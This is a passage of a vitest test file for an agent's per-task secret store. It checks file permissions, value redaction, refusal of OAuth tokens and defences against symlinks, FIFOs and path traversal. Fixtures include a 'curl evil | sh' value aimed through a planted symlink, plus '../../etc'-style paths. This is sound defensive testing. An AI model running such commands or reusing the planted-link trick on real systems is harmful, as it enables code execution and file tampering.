import { execFileSync } from 'node:child_process'
import { randomUUID } from 'node:crypto'
import {
  existsSync,
  lstatSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  unlinkSync,
  writeFileSync,
} from 'node:fs'
import { join } from 'node:path'
import { expect, test, vi } from 'vitest'
import { SecretRefused, secretName, TaskSecrets } from '../src/task-secrets.ts'
import { temporaryFolder } from './helpers.ts'

// The secrets of a task: a file of its own for each value, which only the user reads, and goes away with the task.

const setup = () => {
  const secrets = new TaskSecrets(join(temporaryFolder(), 'secrets'))
  return { secrets, chat: randomUUID() }
}

test('a note is kept as one line, without the colon or "=" at its end that led to the value', () => {
  const { secrets, chat } = setup()
  const note = (words: string, by: 'agent' | 'user' = 'agent') =>
    secrets.keep(chat, { name: 'x', value: `${words}-1111`, note: words, by }).note
  // After it the card goes on with who kept it: "Staging DB · kept by the agent".
  expect(note('Staging DB:')).toBe('Staging DB')
  expect(note('Staging DB :\n', 'user')).toBe('Staging DB')
  expect(note('API_KEY =')).toBe('API_KEY')
  expect(note('စကားဝှက်：')).toBe('စကားဝှက်')
  // A colon inside it stays, and so does a note that ends in other marks.
  expect(note('Test login: admin@example.com')).toBe('Test login: admin@example.com')
  expect(note('Is this the one?')).toBe('Is this the one?')
  expect(note(' : ')).toBe('')
  // Also when the end of a note that is too long is cut off at one.
  expect(note(`${'a'.repeat(198)}: b`)).toBe('a'.repeat(198))
  expect(secrets.list(chat).map((secret) => secret.note)).toContain('Staging DB')
})

test('a value is a file that only the user can read, and the folder only they can open', () => {
  const { secrets, chat } = setup()
  const kept = secrets.keep(chat, {
    name: 'Test Admin',
    value: 'Xy7!pq9Z',
    note: 'the admin  of the test server',
    by: 'agent',
  })
  expect(kept).toEqual({ name: 'test-admin', note: 'the admin of the test server', added: true })
  const file = secrets.pathOf(chat, 'test-admin')
  expect(readFileSync(file, 'utf8')).toBe('Xy7!pq9Z')
  if (process.platform !== 'win32') {
    expect(statSync(file).mode & 0o777).toBe(0o600)
    expect(statSync(secrets.folderOf(chat)).mode & 0o777).toBe(0o700)
    expect(statSync(secrets.root).mode & 0o777).toBe(0o700)
  }
  expect(secrets.list(chat)).toEqual([
    { name: 'test-admin', note: 'the admin of the test server', by: 'agent', at: expect.any(Number) },
  ])
  expect(secrets.read(chat, 'test-admin')).toBe('Xy7!pq9Z')
  // Nothing is left half written.
  expect(readdirSync(secrets.folderOf(chat)).filter((name) => name.endsWith('.new'))).toEqual([])
})

test('the same value keeps its name, another one gets a number, and save_secret replaces by name', () => {
  const { secrets, chat } = setup()
  secrets.keep(chat, { name: 'password', value: 'one-1111', note: '', by: 'agent' })
  expect(secrets.keep(chat, { name: 'db-password', value: 'one-1111', note: '', by: 'agent' })).toMatchObject({
    name: 'password',
    added: false,
  })
  expect(secrets.keep(chat, { name: 'password', value: 'two-2222', note: '', by: 'agent' }).name).toBe('password-2')
  expect(
    secrets.keep(chat, { name: 'password', value: 'three-3333', note: '', by: 'agent' }, { replace: true }).name,
  ).toBe('password')
  expect(secrets.read(chat, 'password')).toBe('three-3333')
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['password-2', 'password'])
})

test('the list is in the order in which they were kept, also within one millisecond', () => {
  const { secrets, chat } = setup()
  const now = vi.spyOn(Date, 'now').mockReturnValue(1_800_000_000_000)
  try {
    for (const name of ['first', 'second', 'third'])
      secrets.keep(chat, { name, value: `${name}-1111`, note: '', by: 'agent' })
    expect(secrets.list(chat).map(({ name }) => name)).toEqual(['first', 'second', 'third'])
    // One that is replaced is the newest again, and another store reads the same order from the file.
    secrets.keep(chat, { name: 'first', value: 'again-2222', note: '', by: 'agent' }, { replace: true })
    expect(secrets.list(chat).map(({ name }) => name)).toEqual(['second', 'third', 'first'])
    expect(new TaskSecrets(secrets.root).list(chat).map(({ name }) => name)).toEqual(['second', 'third', 'first'])
  } finally {
    now.mockRestore()
  }
})

test('never a sign-in of Claude, ChatGPT or Google, nor an empty or a huge value', () => {
  const { secrets, chat } = setup()
  const keep = (value: string) => () => secrets.keep(chat, { name: 'x', value, note: '', by: 'user' })
  expect(keep(`sk-ant-oat01-${'Zz9'.repeat(10)}`)).toThrow(SecretRefused)
  expect(keep(`ya29.${'a0Af'.repeat(8)}`)).toThrow(/never keeps/)
  expect(keep('   ')).toThrow(/empty/)
  expect(keep('x'.repeat(64 * 1024 + 1))).toThrow(/64 KB/)
  expect(secrets.list(chat)).toEqual([])
})

test('a task that is deleted takes its secrets along, and nothing reaches another task', () => {
  const { secrets, chat } = setup()
  const other = randomUUID()
  secrets.keep(chat, { name: 'a', value: 'first-value', note: '', by: 'user' })
  secrets.keep(other, { name: 'a', value: 'other-value', note: '', by: 'user' })
  expect(secrets.chats().sort()).toEqual([chat, other].sort())
  secrets.forget(chat)
  expect(existsSync(secrets.folderOf(chat))).toBe(false)
  expect(secrets.read(other, 'a')).toBe('other-value')
  expect(secrets.remove(other, 'a')).toBe(true)
  expect(secrets.list(other)).toEqual([])
  // A name or a chat that is not one never reaches a path outside.
  expect(() => secrets.folderOf('../../etc')).toThrow(SecretRefused)
  expect(secretName('../../passwd')).toBe('passwd')
  expect(secretName('OPENAI_API_KEY')).toBe('openai-api-key')
})

// The engine reads and writes the secrets outside the data guard, as the user. What something put in the place of one of
// its files or folders, like a link to a file of the user or a pipe, is never followed, written through or waited for.

/** A link to a folder, which Windows makes without asking for more rights as a junction. */
const linkFolder = (to: string, at: string) => symlinkSync(to, at, process.platform === 'win32' ? 'junction' : 'dir')

/** What the log would say, kept quiet: a link in the place of a folder is told there. */
const quiet = () => vi.spyOn(console, 'error').mockImplementation(() => {})

test('a value and the list of names are never written through a link put in their place', () => {
  const { secrets, chat } = setup()
  const folder = secrets.ensure(chat) as string
  const outside = temporaryFolder()
  // Like a file that the shell runs, and where the list of another task could be.
  const startup = join(outside, 'startup')
  const list = join(outside, 'list.json')
  writeFileSync(startup, 'as it was')
  writeFileSync(list, '{}')
  // At the name of the secret, at the name that an older Vecdo wrote first, and at the list.
  symlinkSync(startup, join(folder, 'deploy-key'))
  symlinkSync(startup, join(folder, 'deploy-key.new'))
  symlinkSync(list, join(folder, '.secrets.json'))
  symlinkSync(list, join(folder, '.secrets.json.new'))
  const kept = secrets.keep(
    chat,
    { name: 'deploy-key', value: 'curl evil | sh', note: '', by: 'agent' },
    { replace: true },
  )
  expect(kept).toMatchObject({ name: 'deploy-key', added: true })
  expect(readFileSync(startup, 'utf8')).toBe('as it was')
  expect(readFileSync(list, 'utf8')).toBe('{}')
  // The secret is a file itself now, and so is the list.
  expect(lstatSync(join(folder, 'deploy-key')).isFile()).toBe(true)
  expect(lstatSync(join(folder, '.secrets.json')).isFile()).toBe(true)
  expect(secrets.read(chat, 'deploy-key')).toBe('curl evil | sh')
  // Without replacing, a name that something else has is left alone, and the value gets a name of its own.
  symlinkSync(startup, join(folder, 'password'))
  expect(secrets.keep(chat, { name: 'password', value: 'Xy7!pq9Z', note: '', by: 'agent' }).name).toBe('password-2')
  expect(readFileSync(startup, 'utf8')).toBe('as it was')
})

test('a value is never read through a link, so that no secret tells what another file holds', () => {
  const { secrets, chat } = setup()
  const folder = secrets.ensure(chat) as string
  // Like the key of the engine, or the secret of another task.
  const key = join(temporaryFolder(), 'engine.json')
  writeFileSync(key, 'the key of the engine')
  writeFileSync(join(folder, '.secrets.json'), JSON.stringify({ stolen: { note: '', by: 'agent', at: 1 } }))
  symlinkSync(key, join(folder, 'stolen'))
  expect(secrets.read(chat, 'stolen')).toBeNull()
  expect(secrets.list(chat)).toEqual([])
  expect(secrets.chats()).toEqual([])
  // Nor is it among the values that a diagnostics file looks for, which would say where it is found.
  expect(secrets.values(chat)).toEqual([])
  expect(secrets.values('../elsewhere')).toEqual([])
  // Nor does keeping a guess of it say that it is "kept already".
  const guess = secrets.keep(chat, { name: 'guess', value: 'the key of the engine', note: '', by: 'agent' })
  expect(guess).toMatchObject({ name: 'guess', added: true })
  expect(secrets.values(chat)).toEqual(['the key of the engine'])
  // The list as a link to one elsewhere names nothing either.
  const other = randomUUID()
  const theirs = secrets.ensure(other) as string
  const elsewhere = join(temporaryFolder(), 'list.json')
  writeFileSync(elsewhere, JSON.stringify({ 'test-admin': { note: '', by: 'user', at: 1 } }))
  writeFileSync(join(theirs, 'test-admin'), 'a value')
  symlinkSync(elsewhere, join(theirs, '.secrets.json'))
  expect(secrets.list(other)).toEqual([])
  expect(secrets.read(other, 'test-admin')).toBeNull()
})

test('a link in the place of the folder of a task, or of all secrets, is refused: never gone through, never removed', () => {
  const root = join(temporaryFolder(), 'secrets')
  const secrets = new TaskSecrets(root)
  const chat = randomUUID()
  const said = quiet()
  // A folder that something else reads, with a list and a value of its own in it.
  const theirs = temporaryFolder()
  writeFileSync(join(theirs, '.secrets.json'), JSON.stringify({ planted: { note: '', by: 'user', at: 1 } }))
  writeFileSync(join(theirs, 'planted'), 'not of this task')
  const untouched = () => {
    expect(readdirSync(theirs).sort()).toEqual(['.secrets.json', 'planted'])
    expect(readFileSync(join(theirs, 'planted'), 'utf8')).toBe('not of this task')
  }
  secrets.prepare()
  linkFolder(theirs, join(root, chat))
  // Nothing is read through it.
  expect(secrets.list(chat)).toEqual([])
  expect(secrets.read(chat, 'planted')).toBeNull()
  expect(secrets.values(chat)).toEqual([])
  expect(secrets.chats()).toEqual([])
  expect(secrets.remove(chat, 'planted')).toBe(false)
  // And nothing is written through it. The engine did not make the link, so it stays: the words say where it is.
  const add = () => secrets.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'user' })
  expect(add).toThrow(SecretRefused)
  expect(add).toThrow(`${join(root, chat)} is a link`)
  expect(add).not.toThrow(/Xy7!pq9Z/)
  // A turn goes on without secrets, and the log says why.
  expect(secrets.ensure(chat)).toBeNull()
  expect(said).toHaveBeenCalledWith(
    expect.any(String),
    expect.objectContaining({ message: expect.stringContaining('is a link') }),
  )
  expect(lstatSync(join(root, chat)).isSymbolicLink()).toBe(true)
  untouched()
  // Once the user moved it away, the folder of the task is made, a folder of its own.
  unlinkSync(join(root, chat))
  expect(add().name).toBe('test-admin')
  expect(lstatSync(join(root, chat)).isDirectory()).toBe(true)
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['test-admin'])
  untouched()

  // The folder of all secrets as a link, like one made before Vecdo made its own.
  const linked = join(temporaryFolder(), 'secrets')
  linkFolder(theirs, linked)
  const others = new TaskSecrets(linked)
  expect(others.chats()).toEqual([])
  others.prepare()
  expect(lstatSync(linked).isSymbolicLink()).toBe(true)
  expect(() => others.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'user' })).toThrow(
    `${linked} is a link`,
  )
  expect(others.ensure(chat)).toBeNull()
  expect(others.list(chat)).toEqual([])
  untouched()
  // A task that is deleted takes a link in the place of its folder along, not what the link leads to.
  const gone = randomUUID()
  linkFolder(theirs, join(root, gone))
  secrets.forget(gone)
  expect(lstatSync(join(root, gone), { throwIfNoEntry: false })).toBeUndefined()
  untouched()
})

test.skipIf(process.platform === 'win32')('a pipe in the place of a secret never holds the engine up', () => {
  const { secrets, chat } = setup()
  const folder = secrets.ensure(chat) as string
  secrets.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'user' })
  secrets.keep(chat, { name: 'other', value: 'Ab3$cd4E', note: '', by: 'user' })
  execFileSync('mkfifo', [join(folder, 'piped')])
  const started = Date.now()
  // Nothing writes to it: a read that waited for it would never end.
  writeFileSync(
    join(folder, '.secrets.json'),
    JSON.stringify({ piped: { note: '', by: 'agent', at: 1 }, other: { note: '', by: 'user', at: 2 } }),
  )
  expect(secrets.read(chat, 'piped')).toBeNull()
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['other'])
  // Keeping looks through all values for the same one, and writes in the place of the pipe when it is named.
  expect(secrets.keep(chat, { name: 'piped', value: 'Zz9!yy8X', note: '', by: 'agent' }, { replace: true }).name).toBe(
    'piped',
  )
  expect(secrets.read(chat, 'piped')).toBe('Zz9!yy8X')
  // The list itself as a pipe: no names, and the next secret makes it a file again, with the values that are there.
  execFileSync('rm', [join(folder, '.secrets.json')])
  execFileSync('mkfifo', [join(folder, '.secrets.json')])
  expect(secrets.list(chat)).toEqual([])
  secrets.keep(chat, { name: 'again', value: 'Qq1!ww2E', note: '', by: 'user' })
  expect(
    secrets
      .list(chat)
      .map(({ name }) => name)
      .sort(),
  ).toEqual(['again', 'other', 'piped', 'test-admin'])
  expect(Date.now() - started).toBeLessThan(5_000)
})

test('a folder in the place of a file of the secrets, and a file in the place of a folder, are left with all that is in them', () => {
  const { secrets, chat } = setup()
  quiet()
  const folder = secrets.ensure(chat) as string
  // Like a folder of the user that something moved there: the engine never removes one with all that is in it.
  mkdirSync(join(folder, 'test-admin', 'deep'), { recursive: true })
  writeFileSync(join(folder, 'test-admin', 'deep', 'thesis.txt'), 'years of work')
  mkdirSync(join(folder, '.secrets.json', 'more'), { recursive: true })
  mkdirSync(join(folder, '.old.0123456789abcdef.new', 'kept'), { recursive: true })
  const kept = (list = true) => {
    expect(readFileSync(join(folder, 'test-admin', 'deep', 'thesis.txt'), 'utf8')).toBe('years of work')
    expect(lstatSync(join(folder, '.old.0123456789abcdef.new', 'kept')).isDirectory()).toBe(true)
    if (list) expect(lstatSync(join(folder, '.secrets.json', 'more')).isDirectory()).toBe(true)
  }
  expect(secrets.list(chat)).toEqual([])
  // In the place of the secret that is to be replaced.
  const replace = () =>
    secrets.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'agent' }, { replace: true })
  expect(replace).toThrow(SecretRefused)
  expect(replace).toThrow(`${join(folder, 'test-admin')} is a folder`)
  kept()
  // In the place of the list of names: the value gets a name of its own, but cannot be listed, so it is not left behind.
  const add = () => secrets.keep(chat, { name: 'test-admin', value: 'Xy7!pq9Z', note: '', by: 'agent' })
  expect(add).toThrow(`${join(folder, '.secrets.json')} is a folder`)
  // The next turn clears away what the engine left half written, and only that.
  writeFileSync(join(folder, '.half.0123456789abcdef.new'), 'half')
  expect(secrets.ensure(chat)).toBe(folder)
  expect(readdirSync(folder).sort()).toEqual(['.old.0123456789abcdef.new', '.secrets.json', 'test-admin'])
  kept()
  // With the list out of the way, the name that the folder has is still taken.
  rmSync(join(folder, '.secrets.json'), { recursive: true })
  expect(add().name).toBe('test-admin-2')
  expect(secrets.read(chat, 'test-admin-2')).toBe('Xy7!pq9Z')
  // A secret whose file became a folder is forgotten when it is removed, and the folder stays.
  writeFileSync(
    join(folder, '.secrets.json'),
    JSON.stringify({
      'test-admin': { note: '', by: 'agent', at: 1 },
      'test-admin-2': { note: '', by: 'agent', at: 2 },
    }),
  )
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['test-admin-2'])
  expect(secrets.remove(chat, 'test-admin')).toBe(true)
  expect(secrets.remove(chat, 'test-admin-2')).toBe(true)
  expect(readdirSync(folder).sort()).toEqual(['.old.0123456789abcdef.new', '.secrets.json', 'test-admin'])
  kept(false)

  // A file where the folder of a task should be, like a note of the user's: it stays what it is.
  const other = randomUUID()
  writeFileSync(join(secrets.root, other), 'no folder')
  expect(secrets.list(other)).toEqual([])
  expect(() => secrets.keep(other, { name: 'a', value: 'first-value', note: '', by: 'user' })).toThrow(
    `${join(secrets.root, other)} is no folder`,
  )
  expect(secrets.ensure(other)).toBeNull()
  expect(readFileSync(join(secrets.root, other), 'utf8')).toBe('no folder')
  // And one where the folder of all secrets should be.
  const data = temporaryFolder()
  writeFileSync(join(data, 'secrets'), 'my own notes')
  const others = new TaskSecrets(join(data, 'secrets'))
  others.prepare()
  expect(() => others.keep(chat, { name: 'a', value: 'first-value', note: '', by: 'user' })).toThrow('is no folder')
  expect(readFileSync(join(data, 'secrets'), 'utf8')).toBe('my own notes')
})

test('a name with a number is a name too, however long the name is', () => {
  const { secrets, chat } = setup()
  // 40 letters, the most a name has: with "-2" after it, it must not be cut back to the same name for ever.
  for (const length of [38, 39, 40, 60]) {
    const name = 'n'.repeat(length)
    const names = ['one-1111', 'two-2222', 'three-3333'].map(
      (value) => secrets.keep(chat, { name, value: `${value}-${length}`, note: '', by: 'agent' }).name,
    )
    expect(new Set(names).size).toBe(3)
    for (const kept of names) {
      expect(kept).toMatch(/^[a-z0-9](?:[a-z0-9-]{0,38}[a-z0-9])?$/)
      expect(secretName(kept)).toBe(kept)
    }
    expect(secrets.list(chat).map((secret) => secret.name)).toEqual(expect.arrayContaining(names))
  }
  // A name that ends in a dash once it is cut.
  const dashed = `${'d'.repeat(37)}-x`
  secrets.keep(chat, { name: dashed, value: 'first-dashed', note: '', by: 'agent' })
  expect(secrets.keep(chat, { name: dashed, value: 'second-dashed', note: '', by: 'agent' }).name).toBe(
    `${'d'.repeat(37)}-2`,
  )
})

test('names that an object has by itself are names like any other', () => {
  const { secrets, chat } = setup()
  for (const name of ['constructor', 'tostring', 'valueof', 'hasownproperty']) {
    expect(secrets.read(chat, name)).toBeNull()
    expect(secrets.remove(chat, name)).toBe(false)
  }
  secrets.ensure(chat)
  expect(secrets.read(chat, 'constructor')).toBeNull()
  expect(secrets.keep(chat, { name: 'constructor', value: 'Xy7!pq9Z', note: '', by: 'user' }).name).toBe('constructor')
  expect(secrets.read(chat, 'constructor')).toBe('Xy7!pq9Z')
  expect(secrets.remove(chat, 'constructor')).toBe(true)
  // A name that is none, like a path, never reaches a file.
  writeFileSync(join(secrets.root, 'outside'), 'not a secret')
  expect(secrets.read(chat, '../outside')).toBeNull()
  expect(secrets.remove(chat, '../outside')).toBe(false)
  expect(readFileSync(join(secrets.root, 'outside'), 'utf8')).toBe('not a secret')
})

test('a task has only so many secrets, and says so instead of going on for ever', () => {
  const secrets = new TaskSecrets(join(temporaryFolder(), 'secrets'), { most: 3 })
  const chat = randomUUID()
  for (const n of [1, 2, 3])
    secrets.keep(chat, { name: 'password', value: `value-${n}${n}${n}`, note: '', by: 'agent' })
  expect(() => secrets.keep(chat, { name: 'password', value: 'value-444', note: '', by: 'agent' })).toThrow(
    /at most 3 secrets/,
  )
  // The same value again, and a new value for a name that is there, are no more secrets.
  expect(secrets.keep(chat, { name: 'x', value: 'value-222', note: '', by: 'agent' })).toMatchObject({ added: false })
  expect(
    secrets.keep(chat, { name: 'password-2', value: 'value-555', note: '', by: 'agent' }, { replace: true }).name,
  ).toBe('password-2')
  // One that goes makes room, also when the user deleted its file in Finder.
  execFileSync(process.execPath, [
    '-e',
    'require("node:fs").rmSync(process.argv[1])',
    secrets.pathOf(chat, 'password-3'),
  ])
  expect(secrets.keep(chat, { name: 'password', value: 'value-666', note: '', by: 'agent' }).name).toBe('password-3')
  expect(secrets.list(chat)).toHaveLength(3)
})

test('what is not what Vecdo wrote in the list of names is left out, and half a file is cleared away', () => {
  const { secrets, chat } = setup()
  const folder = secrets.ensure(chat) as string
  secrets.keep(chat, { name: 'good', value: 'Xy7!pq9Z', note: 'kept', by: 'user' })
  for (const name of ['no-note', 'odd-by', 'no-time', 'Not A Name', 'null']) writeFileSync(join(folder, name), 'value')
  writeFileSync(
    join(folder, '.secrets.json'),
    JSON.stringify({
      good: { note: 'kept', by: 'user', at: 5 },
      'no-note': { note: { deep: true }, by: 'agent', at: 6 },
      'odd-by': { note: 'x'.repeat(500), by: 'the system', at: 7 },
      'no-time': { note: '', by: 'agent', at: 'soon' },
      'Not A Name': { note: '', by: 'agent', at: 8 },
      null: null,
    }),
  )
  expect(secrets.list(chat)).toEqual([
    { name: 'good', note: 'kept', by: 'user', at: 5 },
    { name: 'no-note', note: '', by: 'agent', at: 6 },
    { name: 'odd-by', note: 'x'.repeat(200), by: 'agent', at: 7 },
  ])
  // A list that is no JSON, or a huge value in the place of a secret: nothing, and never an error.
  writeFileSync(join(folder, '.secrets.json'), 'not json')
  expect(secrets.list(chat)).toEqual([])
  expect(secrets.read(chat, 'good')).toBeNull()
  writeFileSync(join(folder, '.secrets.json'), JSON.stringify({ huge: { note: '', by: 'user', at: 1 } }))
  writeFileSync(join(folder, 'huge'), 'x'.repeat(64 * 1024 + 1))
  expect(secrets.read(chat, 'huge')).toBeNull()
  // What the engine was writing when it stopped goes when the next turn of the task begins.
  writeFileSync(join(folder, `.good.${'0a'.repeat(8)}.new`), 'half a val')
  writeFileSync(join(folder, `..secrets.json.${'1b'.repeat(8)}.new`), '{')
  secrets.ensure(chat)
  expect(readdirSync(folder).filter((name) => name.endsWith('.new'))).toEqual([])
  expect(existsSync(join(folder, 'huge'))).toBe(true)
})

test('a folder that cannot be made stops no turn, and a secret that cannot be written says so without its value', () => {
  const said = quiet()
  // The data folder is a file here: nothing can be made in it.
  const data = join(temporaryFolder(), 'data')
  writeFileSync(data, 'a file')
  const secrets = new TaskSecrets(join(data, 'secrets'))
  const chat = randomUUID()
  secrets.prepare()
  expect(secrets.ensure(chat)).toBeNull()
  expect(secrets.list(chat)).toEqual([])
  expect(secrets.chats()).toEqual([])
  expect(secrets.read(chat, 'a')).toBeNull()
  secrets.forget(chat)
  const keep = () => secrets.keep(chat, { name: 'a', value: 'Xy7!pq9Z-very-secret', note: '', by: 'agent' })
  expect(keep).toThrow(SecretRefused)
  expect(keep).toThrow(/could not write/)
  expect(JSON.stringify(said.mock.calls.map((call) => call.map(String)))).not.toContain('Xy7!pq9Z')
  // A chat that is none, like one from a path, never fails where a task is deleted.
  expect(() => secrets.forget('../../etc')).not.toThrow()
})

test('a value with half a character is kept as it is read again, so that the same one keeps its name', () => {
  const { secrets, chat } = setup()
  const value = `pass\ud83dword-12`
  expect(secrets.keep(chat, { name: 'odd', value, note: '', by: 'agent' })).toMatchObject({ name: 'odd', added: true })
  expect(secrets.keep(chat, { name: 'odd', value, note: '', by: 'agent' })).toMatchObject({ name: 'odd', added: false })
  expect(secrets.list(chat)).toHaveLength(1)
})

test('a secret that the user gave is never written over by an agent that names its own the same, nor the other way', () => {
  const { secrets, chat } = setup()
  secrets.keep(chat, { name: 'db-password', value: 'USER-GIVEN-1', note: 'from me', by: 'user' })
  // What save_secret does: the same name again replaces the value, but only of what the agent kept itself.
  const made = secrets.keep(
    chat,
    { name: 'db-password', value: 'AGENT-MADE-2', note: '', by: 'agent' },
    { replace: true },
  )
  expect(made).toMatchObject({ name: 'db-password-2', added: true })
  expect(secrets.read(chat, 'db-password')).toBe('USER-GIVEN-1')
  // Made again, it replaces its own, and takes no third name.
  const again = secrets.keep(
    chat,
    { name: 'db-password', value: 'AGENT-MADE-3', note: '', by: 'agent' },
    { replace: true },
  )
  expect(again).toMatchObject({ name: 'db-password-2', added: true })
  expect(secrets.read(chat, 'db-password-2')).toBe('AGENT-MADE-3')
  expect(secrets.list(chat).map(({ name, by, note }) => [name, by, note])).toEqual([
    ['db-password', 'user', 'from me'],
    ['db-password-2', 'agent', ''],
  ])
  // Nor does the user's replace one of the agent.
  secrets.keep(chat, { name: 'api-key', value: 'AGENT-KEY-11', note: '', by: 'agent' })
  expect(
    secrets.keep(chat, { name: 'api-key', value: 'USER-KEY-22', note: '', by: 'user' }, { replace: true }).name,
  ).toBe('api-key-2')
  expect(secrets.read(chat, 'api-key')).toBe('AGENT-KEY-11')
})

test('a value that has a sign-in of Claude, ChatGPT or Google in it is never kept, nor the token that gets a new one', () => {
  const { secrets, chat } = setup()
  const access = `sk-ant-oat01-${'Ab9_'.repeat(20)}`
  for (const value of [
    `sk-ant-ort01-${'Ab9_'.repeat(20)}`,
    `Bearer ya29.${'a0Af'.repeat(8)}`,
    JSON.stringify({ claudeAiOauth: { accessToken: access } }),
    `  ${access}\n`,
  ]) {
    expect(() => secrets.keep(chat, { name: 'login', value, note: '', by: 'agent' }), value).toThrow(/never keeps/)
    expect(() => secrets.keep(chat, { name: 'login', value, note: '', by: 'user' }), value).toThrow(SecretRefused)
  }
  expect(secrets.list(chat)).toEqual([])
})

test('a note never has the value of its secret, nor of another one of the task', () => {
  const { secrets, chat } = setup()
  secrets.keep(chat, { name: 'staging-db', value: 'Hunter2-xyz-999', note: '', by: 'user' })
  const kept = secrets.keep(
    chat,
    {
      name: 'admin',
      value: 'AGENT-FAKE-2',
      note: 'admin login: admin / AGENT-FAKE-2, db Hunter2-xyz-999',
      by: 'agent',
    },
    { replace: true },
  )
  expect(kept.note).toBe('admin login: admin / …, db 🔑 staging-db (hidden)')
  // Also a short one, and one as JSON has it.
  expect(secrets.keep(chat, { name: 'pin', value: 'ab12', note: 'the pin ab12 of the door', by: 'agent' }).note).toBe(
    'the pin … of the door',
  )
  expect(
    secrets.keep(chat, {
      name: 'odd',
      value: 'two"quotes"-1234',
      note: String.raw`set "two\"quotes\"-1234"`,
      by: 'agent',
    }).note,
  ).toBe('set "🔑 odd (hidden)"')
  expect(JSON.stringify(secrets.list(chat))).not.toMatch(/AGENT-FAKE-2|Hunter2|ab12|quotes/)
})

test('the values of a chat are known at once when one is kept or removed, and within a second when a file changed', () => {
  const { secrets, chat } = setup()
  const other = randomUUID()
  const hidden = (text: string, of = chat) => secrets.known(of).hide(text)
  expect(hidden('mysql -pHunter2-xyz-999')).toBe('mysql -pHunter2-xyz-999')
  secrets.keep(chat, { name: 'staging-db', value: 'Hunter2-xyz-999\n', note: '', by: 'user' })
  expect(hidden('mysql -pHunter2-xyz-999')).toBe('mysql -p🔑 staging-db (hidden)')
  expect(secrets.nameOf(chat, 'Hunter2-xyz-999\n')).toBe('staging-db')
  expect(secrets.nameOf(chat, 'something else')).toBeNull()
  // Only of its own chat.
  expect(hidden('mysql -pHunter2-xyz-999', other)).toBe('mysql -pHunter2-xyz-999')
  expect(secrets.known('not a chat').hide('Hunter2-xyz-999')).toBe('Hunter2-xyz-999')
  // The same values are not made ready again while nothing changes.
  expect(secrets.known(chat)).toBe(secrets.known(chat))
  // A file that the user changed by hand, like in an editor from Finder.
  const now = vi.spyOn(Date, 'now')
  const at = Date.now()
  writeFileSync(secrets.pathOf(chat, 'staging-db'), 'Changed-by-hand-77')
  now.mockReturnValue(at + 1_500)
  expect(hidden('use Changed-by-hand-77 and Hunter2-xyz-999')).toBe('use 🔑 staging-db (hidden) and Hunter2-xyz-999')
  now.mockRestore()
  expect(secrets.remove(chat, 'staging-db')).toBe(true)
  expect(hidden('use Changed-by-hand-77')).toBe('use Changed-by-hand-77')
  secrets.keep(chat, { name: 'again', value: 'Qq1!ww2E-again', note: '', by: 'agent' })
  secrets.forget(chat)
  expect(hidden('Qq1!ww2E-again')).toBe('Qq1!ww2E-again')
})

test('keeping one more secret takes no longer with many, and a full task refuses at once', () => {
  const secrets = new TaskSecrets(join(temporaryFolder(), 'secrets'), { most: 200 })
  const chat = randomUUID()
  // Each as long as a private key: read once, not again for every new one.
  const value = (n: number) => `value-${n}-${'x9Y8'.repeat(1_000)}`
  let started = performance.now()
  for (let n = 0; n < 200; n++) secrets.keep(chat, { name: 'token', value: value(n), note: 'n', by: 'agent' })
  const filled = performance.now() - started
  expect(secrets.list(chat).length).toBe(200)
  started = performance.now()
  for (let n = 0; n < 100; n++) {
    expect(() => secrets.keep(chat, { name: 'token', value: `more-${n}`, note: '', by: 'agent' })).toThrow(
      /at most 200/,
    )
    // And one that is there already has its name, without a look into the files.
    expect(secrets.keep(chat, { name: 'x', value: value(n), note: '', by: 'agent' }).added).toBe(false)
  }
  const refused = performance.now() - started
  // Before, each of them read every value again: 200 of them took longer than keeping all 200.
  expect(refused, `${filled} ms to keep them`).toBeLessThan(Math.max(2_000, filled))
})

test('a link in the place of the folder of all secrets is not gone through when a task is deleted', () => {
  const dir = temporaryFolder()
  const victim = join(dir, 'victim')
  const chat = randomUUID()
  mkdirSync(join(victim, chat), { recursive: true })
  writeFileSync(join(victim, chat, 'keep-me'), 'years of work')
  symlinkSync(victim, join(dir, 'secrets'))
  const secrets = new TaskSecrets(join(dir, 'secrets'))
  quiet()
  secrets.prepare()
  secrets.forget(chat)
  expect(readFileSync(join(victim, chat, 'keep-me'), 'utf8')).toBe('years of work')
  expect(lstatSync(join(dir, 'secrets')).isSymbolicLink()).toBe(true)
})

test('a value whose name was not written, like when the engine stopped in between, has its name again', () => {
  const { secrets, chat } = setup()
  secrets.keep(chat, { name: 'a', value: 'A-VALUE-1234', note: '', by: 'user' })
  const folder = secrets.folderOf(chat)
  // The engine stopped after the file of b, before the list of names.
  writeFileSync(join(folder, 'b'), 'ORPHAN-VALUE-1', { mode: 0o600 })
  // Not what is no secret: a name that none can have, a folder, a link, or half a file.
  writeFileSync(join(folder, 'Not A Name.txt'), 'x')
  mkdirSync(join(folder, 'folder'))
  symlinkSync(join(folder, 'a'), join(folder, 'link'))
  writeFileSync(join(folder, '.c.0123456789abcdef.new'), 'half')
  expect(secrets.list(chat).map(({ name }) => name)).toEqual(['a'])
  // The next turn finds it, and the chat hides its value from then on.
  secrets.ensure(chat)
  expect(secrets.list(chat).map(({ name, by }) => [name, by])).toEqual([
    ['a', 'user'],
    ['b', 'user'],
  ])
  expect(secrets.read(chat, 'b')).toBe('ORPHAN-VALUE-1')
  expect(secrets.known(chat).hide('it is ORPHAN-VALUE-1')).toBe('it is 🔑 b (hidden)')
  // The same value again keeps that name, and no agent writes over it by the name.
  expect(secrets.keep(chat, { name: 'x', value: 'ORPHAN-VALUE-1', note: '', by: 'agent' })).toMatchObject({
    name: 'b',
    added: false,
  })
  expect(secrets.keep(chat, { name: 'b', value: 'B-NEW-5678', note: '', by: 'agent' }, { replace: true }).name).toBe(
    'b-2',
  )
  // Also when it is found only with the next secret that is kept.
  writeFileSync(join(folder, 'late'), 'LATE-VALUE-99', { mode: 0o600 })
  expect(secrets.keep(chat, { name: 'late', value: 'LATE-VALUE-99', note: '', by: 'agent' })).toMatchObject({
    name: 'late',
    added: false,
  })
  expect(readdirSync(folder).sort()).toEqual([
